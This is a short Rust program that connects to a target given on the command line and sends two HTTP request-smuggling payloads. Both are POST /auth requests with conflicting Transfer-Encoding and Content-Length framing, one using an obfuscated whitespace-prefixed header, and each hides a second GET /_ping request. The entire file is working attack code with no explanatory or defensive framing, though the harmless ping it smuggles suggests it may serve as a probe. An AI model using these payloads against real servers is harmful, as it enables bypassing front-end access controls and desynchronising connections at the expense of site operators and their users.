use std::io::Write;
use std::net::TcpStream;

fn main() {
    let target = std::env::args().nth(1).unwrap();
    let mut s = TcpStream::connect(target).unwrap();
    for smuggle in [
        &b"POST /auth HTTP/1.1\r\nHost: d\r\nTransfer-Encoding: chunked\r\nContent-Length: 5\r\n\r\n0\r\n\r\nGET /_ping HTTP/1.1\r\nHost: d\r\n\r\n"[..],
        &b"POST /auth HTTP/1.1\r\nHost: d\r\n Transfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /_ping HTTP/1.1\r\nHost: d\r\n\r\n"[..],
    ] {
        s.write_all(smuggle).unwrap();
    }
}
